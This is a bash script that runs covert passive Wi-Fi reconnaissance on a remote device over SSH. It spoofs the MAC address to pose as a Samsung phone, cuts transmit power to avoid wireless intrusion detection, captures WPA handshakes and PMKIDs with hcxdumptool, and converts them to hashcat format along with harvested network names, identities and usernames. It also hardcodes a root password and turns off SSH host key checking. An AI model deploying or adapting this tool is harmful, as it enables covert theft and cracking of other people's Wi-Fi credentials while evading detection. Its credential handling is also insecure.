#!/bin/bash
# STEALTH PASSIVE RECON — Zero TX, low entropy, WIDS-invisible
# Uses hcxdumptool in passive-only mode (no deauth, no probe)
# All data stored locally on SD card — minimal network traffic

PINE="root@100.120.41.2"
PASS="Abby760*"
SSH="sshpass -p '$PASS' ssh -o StrictHostKeyChecking=no -o ConnectTimeout=10 $PINE"

DURATION="${1:-120}"  # Default 2 min
TIMESTAMP=$(date +%Y%m%d_%H%M%S)

echo "[*] STEALTH MODE — passive only, zero TX"
echo "[*] Duration: ${DURATION}s"

eval $SSH "
  # --- OPSEC PREP ---
  # Randomize MAC to common vendor (Samsung Galaxy OUI)
  ip link set wlan1 down
  macchanger -m 8C:F5:A3:\$(openssl rand -hex 1 | head -c2):\$(openssl rand -hex 1 | head -c2):\$(openssl rand -hex 1 | head -c2) wlan1 2>/dev/null
  
  # Enable monitor mode
  iw dev wlan1 set type monitor
  ip link set wlan1 up

  # Lower TX power on AP radio to reduce footprint
  iw dev wlan0 set txpower fixed 500  # 5 dBm (very low, ~3m range)

  # --- PASSIVE CAPTURE ---
  # hcxdumptool flags:
  #   --disable_deauthentication  = NO deauth (critical for stealth)
  #   --disable_proberequest      = NO probe requests sent
  #   --disable_association       = NO association attempts  
  #   --disable_reassociation     = NO reassociation
  #   --enable_status=1           = Minimal status output
  echo '[*] Starting passive capture...'
  timeout ${DURATION} hcxdumptool \
    -i wlan1 \
    -o /sd/captures/${TIMESTAMP}_stealth.pcapng \
    --disable_deauthentication \
    --disable_proberequest \
    --disable_association \
    --disable_reassociation \
    --enable_status=1 2>&1

  echo ''
  echo '[+] Capture complete'

  # --- PROCESS RESULTS ---
  echo '[*] Processing capture...'
  
  # Convert to hashcat format (PMKID + EAPOL)
  hcxpcapngtool \
    -o /sd/handshakes/${TIMESTAMP}_hash.22000 \
    -E /sd/recon/${TIMESTAMP}_essids.txt \
    -I /sd/recon/${TIMESTAMP}_identities.txt \
    -U /sd/recon/${TIMESTAMP}_usernames.txt \
    /sd/captures/${TIMESTAMP}_stealth.pcapng 2>&1

  # Quick stats
  PCAP_SIZE=\$(ls -lh /sd/captures/${TIMESTAMP}_stealth.pcapng 2>/dev/null | awk '{print \$5}')
  ESSID_COUNT=\$(wc -l < /sd/recon/${TIMESTAMP}_essids.txt 2>/dev/null || echo 0)
  HASH_COUNT=\$(wc -l < /sd/handshakes/${TIMESTAMP}_hash.22000 2>/dev/null || echo 0)

  echo ''
  echo '=== STEALTH RECON RESULTS ==='
  echo \"Capture size: \${PCAP_SIZE}\"
  echo \"Networks seen: \${ESSID_COUNT}\"
  echo \"Hashes captured: \${HASH_COUNT}\"
  echo \"Files: /sd/captures/${TIMESTAMP}_stealth.pcapng\"

  # --- CLEANUP ---
  # Restore TX power
  iw dev wlan0 set txpower fixed 2300  # Back to normal
  
  # Restore wlan1
  ip link set wlan1 down
  iw dev wlan1 set type managed
  macchanger -p wlan1 2>/dev/null  # Restore original MAC
  ip link set wlan1 up
  
  echo '[+] Interfaces restored, stealth recon complete'
"
